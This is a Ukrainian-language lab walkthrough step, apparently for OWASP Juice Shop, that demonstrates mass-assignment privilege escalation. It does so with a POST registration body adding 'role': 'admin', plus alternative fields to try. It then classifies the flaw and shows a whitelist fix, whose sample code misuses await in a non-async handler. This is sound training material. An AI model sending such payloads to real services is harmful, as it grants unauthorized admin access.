# 🎭 Крок 6: Mass Assignment

## Мета
Виявити Mass Assignment — можливість встановити будь-які поля об'єкта

---

## 📋 Що таке Mass Assignment?

**Mass Assignment** — вразливість, коли API дозволяє встановити будь-які поля об'єкта, включаючи привілейовані (role, isAdmin, balance).

---

## 🚀 Виконання

### Створення admin-користувача

POST запит:
```
POST http://localhost:3000/api/Users
```

Body:
```json
{
  "email": "hacker@example.com",
  "password": "Hacker123!",
  "passwordRepeat": "Hacker123!",
  "securityQuestion": {
    "id": 1,
    "answer": "test"
  },
  "role": "admin"
}
```

---

## ✅ Результат

Якщо реєстрація успішна — ви отримали **admin права** без дозволу!

Альтернативні спроби:
```json
"isAdmin": true
"role": "admin"
"deluxeToken": "special"
```

---

## 🔴 Проблема

API приймає **всі поля** з request body без валідації!

---

## 📊 Класифікація

- **STRIDE**: Elevation of Privilege
- **CWE**: CWE-915 (Improperly Controlled Modification of Dynamically-Determined Object Attributes)
- **OWASP**: API6:2023 - Mass Assignment

---

## 🛡️ Правильна реалізація

```javascript
// Whitelist дозволених полів
const allowedFields = ['email', 'password', 'securityQuestion'];

app.post('/api/Users', (req, res) => {
  const userData = {};
  
  // Копіюємо ЛИШЕ дозволені поля
  allowedFields.forEach(field => {
    if (req.body[field]) {
      userData[field] = req.body[field];
    }
  });
  
  // role встановлюється автоматично
  userData.role = 'customer';
  
  const user = await User.create(userData);
  res.json(user);
});
```

---

## 📸 Скриншот

`lab/screenshots/06_mass_assignment.png`

---

👉 **Наступний крок**: [07_sqli.md](./07_sqli.md)

**Статус**: 🔴 Mass Assignment виявлено  
**Severity**: CRITICAL
